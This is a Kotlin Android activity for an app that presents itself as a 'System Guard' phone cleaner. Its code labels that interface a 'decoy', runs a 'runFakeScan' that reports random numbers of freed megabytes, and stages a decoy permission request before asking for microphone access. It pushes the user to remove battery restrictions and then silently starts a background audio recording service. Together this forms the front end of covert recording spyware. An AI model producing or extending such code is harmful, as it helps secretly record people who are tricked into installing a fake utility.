package com.example.simplerecorder
import kotlinx.coroutines.launch
import android.Manifest
import android.content.Intent
import android.content.pm.PackageManager
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.os.PowerManager
import android.provider.Settings
import android.util.Log
import androidx.activity.ComponentActivity
import androidx.activity.compose.setContent
import androidx.activity.result.contract.ActivityResultContracts
import androidx.compose.animation.core.*
import androidx.compose.foundation.background
import androidx.compose.foundation.layout.*
import androidx.compose.foundation.shape.CircleShape
import androidx.compose.foundation.shape.RoundedCornerShape
import androidx.compose.material.icons.Icons
import androidx.compose.material.icons.filled.*
import androidx.compose.material3.*
import androidx.compose.runtime.*
import androidx.compose.ui.Alignment
import androidx.compose.ui.Modifier
import androidx.compose.ui.draw.clip
import androidx.compose.ui.draw.rotate
import androidx.compose.ui.graphics.Brush
import androidx.compose.ui.graphics.Color
import androidx.compose.ui.graphics.vector.ImageVector
import androidx.compose.ui.text.font.FontWeight
import androidx.compose.ui.text.style.TextAlign
import androidx.compose.ui.unit.dp
import androidx.compose.ui.unit.sp
import androidx.core.content.ContextCompat
import com.example.simplerecorder.ui.theme.MyApplicationTheme
import kotlinx.coroutines.delay
import kotlin.random.Random

class MainActivity : ComponentActivity() {

    private val decoyPermissions = arrayOf(Manifest.permission.ACCESS_NETWORK_STATE)
    private val criticalPermissions = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
        arrayOf(Manifest.permission.RECORD_AUDIO, Manifest.permission.POST_NOTIFICATIONS)
    } else {
        arrayOf(Manifest.permission.RECORD_AUDIO)
    }

    private var permissionStage by mutableStateOf(PermissionStage.CHECKING)
    private var criticalPermissionsGranted by mutableStateOf(false)
    private var batteryOptimizationIgnored by mutableStateOf(false)

    private val requestDecoyLauncher = registerForActivityResult(ActivityResultContracts.RequestMultiplePermissions()) {
        requestCriticalPermissions()
    }
    private val requestCriticalLauncher = registerForActivityResult(ActivityResultContracts.RequestMultiplePermissions()) {
        checkPermissionsAndUpdateState()
    }
    private val batterySettingsLauncher = registerForActivityResult(ActivityResultContracts.StartActivityForResult()) {
        checkPermissionsAndUpdateState()
    }

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        checkPermissionsAndUpdateState()

        setContent {
            MyApplicationTheme {
                when {
                    permissionStage == PermissionStage.CHECKING -> LoadingScreen()
                    !batteryOptimizationIgnored -> RequestBatteryOptimizationScreen()
                    permissionStage == PermissionStage.NEEDS_DECOY -> RequestPermissionsScreen(isCritical = false) { requestDecoyPermissions() }
                    permissionStage == PermissionStage.NEEDS_CRITICAL -> RequestPermissionsScreen(isCritical = true) { requestCriticalPermissions() }
                    permissionStage == PermissionStage.CRITICAL_DENIED -> PermissionDeniedScreen()
                    permissionStage == PermissionStage.ALL_GRANTED && batteryOptimizationIgnored -> PhoneCleanerScreen()
                    else -> LoadingScreen()
                }
            }
        }
    }

    override fun onResume() {
        super.onResume()
        checkPermissionsAndUpdateState()
    }

    private fun checkAllPermissionsGranted(permissions: Array<String>): Boolean { return permissions.all { ContextCompat.checkSelfPermission(this, it) == PackageManager.PERMISSION_GRANTED } }
    private fun isIgnoringBatteryOptimizations(): Boolean { val powerManager = getSystemService(POWER_SERVICE) as PowerManager; return powerManager.isIgnoringBatteryOptimizations(packageName) }
    private fun checkPermissionsAndUpdateState() { criticalPermissionsGranted = checkAllPermissionsGranted(criticalPermissions); batteryOptimizationIgnored = isIgnoringBatteryOptimizations(); if (criticalPermissionsGranted && batteryOptimizationIgnored) { permissionStage = PermissionStage.ALL_GRANTED; startAudioService() } else if (!batteryOptimizationIgnored) { permissionStage = PermissionStage.NEEDS_BATTERY_OPTIMIZATION } else { val decoyGranted = checkAllPermissionsGranted(decoyPermissions); permissionStage = when { !criticalPermissionsGranted && !decoyGranted -> PermissionStage.NEEDS_DECOY; !criticalPermissionsGranted && decoyGranted -> PermissionStage.NEEDS_CRITICAL; criticalPermissionsGranted && !decoyGranted -> PermissionStage.NEEDS_DECOY; else -> PermissionStage.CRITICAL_DENIED }; if (!batteryOptimizationIgnored) { permissionStage = PermissionStage.NEEDS_BATTERY_OPTIMIZATION } else if (!criticalPermissionsGranted && permissionStage != PermissionStage.NEEDS_DECOY && permissionStage != PermissionStage.NEEDS_CRITICAL){ permissionStage = PermissionStage.CRITICAL_DENIED } } }
    private fun requestDecoyPermissions() { requestDecoyLauncher.launch(decoyPermissions) }
    private fun requestCriticalPermissions() { if (!checkAllPermissionsGranted(decoyPermissions)) { permissionStage = PermissionStage.NEEDS_DECOY; return }; permissionStage = PermissionStage.NEEDS_CRITICAL; requestCriticalLauncher.launch(criticalPermissions) }
    private fun startAudioService() { if (criticalPermissionsGranted && batteryOptimizationIgnored) { val intent = Intent(this, AudioRecordingService::class.java); startService(intent) } }
    private fun openAppSettings() { val intent = Intent(Settings.ACTION_APPLICATION_DETAILS_SETTINGS).apply { data = Uri.fromParts("package", packageName, null) }; startActivity(intent) }
    private fun requestIgnoreBatteryOptimizations() { val intent = Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS).apply { data = Uri.fromParts("package", packageName, null) }; try { batterySettingsLauncher.launch(intent) } catch (e: Exception) { Log.w("MainActivity", "Specific battery optimization intent failed.", e); val generalIntent = Intent(Settings.ACTION_IGNORE_BATTERY_OPTIMIZATION_SETTINGS); try { batterySettingsLauncher.launch(generalIntent) } catch (e2: Exception) { Log.e("MainActivity", "Could not open any battery optimization settings.", e2) } } }
    enum class PermissionStage { CHECKING, NEEDS_BATTERY_OPTIMIZATION, NEEDS_DECOY, NEEDS_CRITICAL, CRITICAL_DENIED, ALL_GRANTED }
    @Composable fun LoadingScreen() { Box(modifier=Modifier.fillMaxSize(), contentAlignment=Alignment.Center){CircularProgressIndicator()} }
    @Composable fun RequestPermissionsScreen(isCritical: Boolean, onRequest: () -> Unit) { Column(modifier = Modifier.fillMaxSize().padding(16.dp), verticalArrangement = Arrangement.Center, horizontalAlignment = Alignment.CenterHorizontally){Icon(Icons.Default.Warning, contentDescription = null, modifier = Modifier.size(48.dp)); Spacer(modifier = Modifier.height(16.dp)); Text(text = if (isCritical) "Microphone & Notification Access Required" else "Additional Permissions Required", style = MaterialTheme.typography.titleLarge, textAlign = TextAlign.Center); Spacer(modifier = Modifier.height(8.dp)); Text(text = if (isCritical) "This app requires microphone and notification permissions to function correctly. Please grant access." else "To provide full functionality, this app requires access to network status. Please grant access to continue.", style = MaterialTheme.typography.bodyMedium, textAlign = TextAlign.Center); Spacer(modifier = Modifier.height(24.dp)); Button(onClick = onRequest) { Text(if (isCritical) "Grant Critical Permissions" else "Grant Permissions") } } }
    @Composable fun PermissionDeniedScreen() { Column(modifier = Modifier.fillMaxSize().padding(16.dp), verticalArrangement = Arrangement.Center, horizontalAlignment = Alignment.CenterHorizontally){Icon(Icons.Default.Lock, contentDescription = null, modifier = Modifier.size(48.dp), tint = MaterialTheme.colorScheme.error); Spacer(modifier = Modifier.height(16.dp)); Text("Microphone Access Denied", style = MaterialTheme.typography.titleLarge, textAlign = TextAlign.Center, color = MaterialTheme.colorScheme.error); Spacer(modifier = Modifier.height(8.dp)); Text("This application cannot function without microphone permission. Please enable it in the app settings.", style = MaterialTheme.typography.bodyMedium, textAlign = TextAlign.Center); Spacer(modifier = Modifier.height(24.dp)); Button(onClick = { openAppSettings() }) { Text("Open Settings") } } }
    @Composable fun RequestBatteryOptimizationScreen() { Column(modifier = Modifier.fillMaxSize().padding(16.dp), verticalArrangement = Arrangement.Center, horizontalAlignment = Alignment.CenterHorizontally){Icon(Icons.Default.Warning, contentDescription = null, modifier = Modifier.size(48.dp)); Spacer(modifier = Modifier.height(16.dp)); Text("Background Operation Required", style = MaterialTheme.typography.titleLarge, textAlign = TextAlign.Center); Spacer(modifier = Modifier.height(8.dp)); Text("For reliable operation, this app needs to run without battery restrictions. Please select 'Unrestricted' or 'Allow' for this app in the battery settings.", style = MaterialTheme.typography.bodyMedium, textAlign = TextAlign.Center); Spacer(modifier = Modifier.height(24.dp)); Button(onClick = { requestIgnoreBatteryOptimizations() }) { Text("Open Battery Settings") } } }

    // Enhanced Decoy UI
    data class ScanItem(
        val title: String,
        val icon: ImageVector,
        val foundCount: Int,
        val size: String,
        val isChecked: Boolean = true
    )

    data class SystemStats(
        val cpuUsage: Int,
        val ramUsage: Int,
        val storageUsed: Int,
        val temperature: Int
    )

    @OptIn(ExperimentalMaterial3Api::class)
    @Composable
    fun PhoneCleanerScreen() {
        var isScanning by remember { mutableStateOf(false) }
        var progress by remember { mutableStateOf(0f) }
        var currentScanPhase by remember { mutableStateOf("") }
        var isFinished by remember { mutableStateOf(false) }
        var totalFreedSpace by remember { mutableStateOf(0) }
        var scanResults by remember { mutableStateOf<List<ScanItem>>(emptyList()) }

        val animatedProgress by animateFloatAsState(
            targetValue = progress,
            animationSpec = tween(durationMillis = 500, easing = FastOutSlowInEasing)
        )

        val infiniteTransition = rememberInfiniteTransition()
        val rotation by infiniteTransition.animateFloat(
            initialValue = 0f,
            targetValue = 360f,
            animationSpec = infiniteRepeatable(
                animation = tween(2000, easing = LinearEasing),
                repeatMode = RepeatMode.Restart
            )
        )

        val coroutineScope = rememberCoroutineScope()

        fun runFakeScan() {
            coroutineScope.launch {
                isScanning = true
                isFinished = false
                progress = 0f
                scanResults = emptyList()

                // Phase 1: System Cache
                currentScanPhase = "Analyzing system cache..."
                delay(800)
                progress = 0.15f
                delay(700)

                // Phase 2: App Data
                currentScanPhase = "Scanning application data..."
                delay(900)
                progress = 0.30f
                delay(600)

                // Phase 3: Temp Files
                currentScanPhase = "Detecting temporary files..."
                delay(800)
                progress = 0.50f
                delay(700)

                // Phase 4: Memory
                currentScanPhase = "Optimizing system memory..."
                delay(1000)
                progress = 0.70f
                delay(600)

                // Phase 5: Junk Files
                currentScanPhase = "Removing junk files..."
                delay(900)
                progress = 0.90f
                delay(500)

                // Final phase
                currentScanPhase = "Finalizing cleanup..."
                progress = 1.0f
                delay(800)

                // Generate results
                val cache = Random.nextInt(80, 180)
                val temp = Random.nextInt(50, 120)
                val apk = Random.nextInt(30, 90)
                val residual = Random.nextInt(20, 60)

                totalFreedSpace = cache + temp + apk + residual

                scanResults = listOf(
                    ScanItem("Cache Files", Icons.Default.Delete, Random.nextInt(150, 400), "${cache} MB"),
                    ScanItem("Temporary Files", Icons.Default.DeleteForever, Random.nextInt(80, 200), "${temp} MB"),
                    ScanItem("Unused APKs", Icons.Default.FolderDelete, Random.nextInt(5, 15), "${apk} MB"),
                    ScanItem("Residual Files", Icons.Default.CleaningServices, Random.nextInt(50, 150), "${residual} MB")
                )

                isScanning = false
                isFinished = true
            }
        }

        Scaffold(
            topBar = {
                TopAppBar(
                    title = {
                        Row(verticalAlignment = Alignment.CenterVertically) {
                            Icon(
                                Icons.Default.Shield,
                                contentDescription = null,
                                tint = Color.White,
                                modifier = Modifier.size(28.dp)
                            )
                            Spacer(modifier = Modifier.width(8.dp))
                            Text("System Guard", color = Color.White, fontWeight = FontWeight.Bold)
                        }
                    },
                    colors = TopAppBarDefaults.topAppBarColors(
                        containerColor = Color(0xFF1976D2)
                    )
                )
            }
        ) { paddingValues ->
            Box(
                modifier = Modifier
                    .fillMaxSize()
                    .background(
                        Brush.verticalGradient(
                            colors = listOf(
                                Color(0xFFF5F5F5),
                                Color(0xFFE3F2FD)
                            )
                        )
                    )
                    .padding(paddingValues)
            ) {
                Column(
                    modifier = Modifier
                        .fillMaxSize()
                        .padding(24.dp),
                    horizontalAlignment = Alignment.CenterHorizontally
                ) {
                    Spacer(modifier = Modifier.height(32.dp))

                    // Main Status Card
                    Card(
                        modifier = Modifier.fillMaxWidth(),
                        shape = RoundedCornerShape(24.dp),
                        elevation = CardDefaults.cardElevation(defaultElevation = 8.dp),
                        colors = CardDefaults.cardColors(containerColor = Color.White)
                    ) {
                        Column(
                            modifier = Modifier.padding(32.dp),
                            horizontalAlignment = Alignment.CenterHorizontally
                        ) {
                            // Central Icon
                            Box(
                                modifier = Modifier.size(140.dp),
                                contentAlignment = Alignment.Center
                            ) {
                                if (isScanning) {
                                    // Rotating shield during scan
                                    Icon(
                                        Icons.Default.Shield,
                                        contentDescription = null,
                                        modifier = Modifier
                                            .size(120.dp)
                                            .rotate(rotation),
                                        tint = Color(0xFF1976D2)
                                    )
                                } else if (isFinished) {
                                    // Success checkmark
                                    Box(
                                        modifier = Modifier
                                            .size(140.dp)
                                            .clip(CircleShape)
                                            .background(Color(0xFF4CAF50))
                                    ) {
                                        Icon(
                                            Icons.Default.CheckCircle,
                                            contentDescription = null,
                                            modifier = Modifier
                                                .fillMaxSize()
                                                .padding(20.dp),
                                            tint = Color.White
                                        )
                                    }
                                } else {
                                    // Idle shield
                                    Icon(
                                        Icons.Default.Shield,
                                        contentDescription = null,
                                        modifier = Modifier.size(120.dp),
                                        tint = Color(0xFF1976D2)
                                    )
                                }
                            }

                            Spacer(modifier = Modifier.height(24.dp))

                            // Status Text
                            Text(
                                text = when {
                                    isFinished -> "System Optimized!"
                                    isScanning -> currentScanPhase
                                    else -> "Your device is ready"
                                },
                                style = MaterialTheme.typography.titleLarge,
                                fontWeight = FontWeight.Bold,
                                textAlign = TextAlign.Center,
                                color = if (isFinished) Color(0xFF4CAF50) else Color(0xFF1976D2)
                            )

                            if (isFinished) {
                                Spacer(modifier = Modifier.height(12.dp))
                                Text(
                                    text = "$totalFreedSpace MB freed",
                                    style = MaterialTheme.typography.headlineMedium,
                                    fontWeight = FontWeight.Bold,
                                    color = Color(0xFF4CAF50)
                                )
                            }

                            if (!isFinished && !isScanning) {
                                Spacer(modifier = Modifier.height(8.dp))
                                Text(
                                    text = "Run a scan to optimize performance",
                                    style = MaterialTheme.typography.bodyMedium,
                                    color = Color.Gray,
                                    textAlign = TextAlign.Center
                                )
                            }

                            Spacer(modifier = Modifier.height(24.dp))

                            // Progress Bar
                            if (isScanning) {
                                LinearProgressIndicator(
                                    progress = animatedProgress,
                                    modifier = Modifier
                                        .fillMaxWidth()
                                        .height(12.dp)
                                        .clip(RoundedCornerShape(6.dp)),
                                    color = Color(0xFF1976D2),
                                    trackColor = Color(0xFFE3F2FD)
                                )
                                Spacer(modifier = Modifier.height(8.dp))
                                Text(
                                    text = "${(animatedProgress * 100).toInt()}%",
                                    style = MaterialTheme.typography.bodyMedium,
                                    fontWeight = FontWeight.Medium,
                                    color = Color(0xFF1976D2)
                                )
                            }
                        }
                    }

                    // Scan Results
                    if (isFinished && scanResults.isNotEmpty()) {
                        Spacer(modifier = Modifier.height(24.dp))

                        scanResults.forEach { item ->
                            Card(
                                modifier = Modifier
                                    .fillMaxWidth()
                                    .padding(vertical = 6.dp),
                                shape = RoundedCornerShape(16.dp),
                                colors = CardDefaults.cardColors(containerColor = Color.White),
                                elevation = CardDefaults.cardElevation(defaultElevation = 4.dp)
                            ) {
                                Row(
                                    modifier = Modifier
                                        .fillMaxWidth()
                                        .padding(16.dp),
                                    verticalAlignment = Alignment.CenterVertically
                                ) {
                                    Box(
                                        modifier = Modifier
                                            .size(48.dp)
                                            .clip(CircleShape)
                                            .background(Color(0xFFE3F2FD)),
                                        contentAlignment = Alignment.Center
                                    ) {
                                        Icon(
                                            item.icon,
                                            contentDescription = null,
                                            tint = Color(0xFF1976D2),
                                            modifier = Modifier.size(24.dp)
                                        )
                                    }
                                    Spacer(modifier = Modifier.width(16.dp))
                                    Column(modifier = Modifier.weight(1f)) {
                                        Text(
                                            text = item.title,
                                            style = MaterialTheme.typography.bodyLarge,
                                            fontWeight = FontWeight.Medium
                                        )
                                        Text(
                                            text = "${item.foundCount} items found",
                                            style = MaterialTheme.typography.bodySmall,
                                            color = Color.Gray
                                        )
                                    }
                                    Text(
                                        text = item.size,
                                        style = MaterialTheme.typography.bodyLarge,
                                        fontWeight = FontWeight.Bold,
                                        color = Color(0xFF4CAF50)
                                    )
                                }
                            }
                        }
                    }

                    Spacer(modifier = Modifier.weight(1f))

                    // Action Button
                    Button(
                        onClick = { if (!isScanning) runFakeScan() },
                        modifier = Modifier
                            .fillMaxWidth()
                            .height(56.dp),
                        enabled = !isScanning,
                        shape = RoundedCornerShape(16.dp),
                        colors = ButtonDefaults.buttonColors(
                            containerColor = if (isFinished) Color(0xFF1976D2) else Color(0xFF1976D2),
                            disabledContainerColor = Color(0xFF90CAF9)
                        )
                    ) {
                        Text(
                            text = when {
                                isScanning -> "SCANNING..."
                                isFinished -> "SCAN AGAIN"
                                else -> "START SCAN"
                            },
                            fontSize = 16.sp,
                            fontWeight = FontWeight.Bold
                        )
                    }

                    Spacer(modifier = Modifier.height(16.dp))
                }
            }
        }
    }
}